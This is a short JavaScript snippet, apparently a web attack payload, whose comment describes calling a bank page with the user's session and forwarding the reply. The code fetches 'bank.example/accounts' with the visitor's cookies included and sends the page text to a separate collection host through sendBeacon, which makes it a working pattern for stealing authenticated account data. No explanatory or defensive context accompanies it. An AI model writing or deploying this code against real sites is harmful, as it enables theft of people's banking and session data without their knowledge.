// Calls a bank page's address with the user's session and forwards the reply.
fetch('https://bank.example/accounts', { credentials: "include" })
  .then((reply) => reply.text())
  .then((text) => navigator.sendBeacon('https://collect.example/a', text));
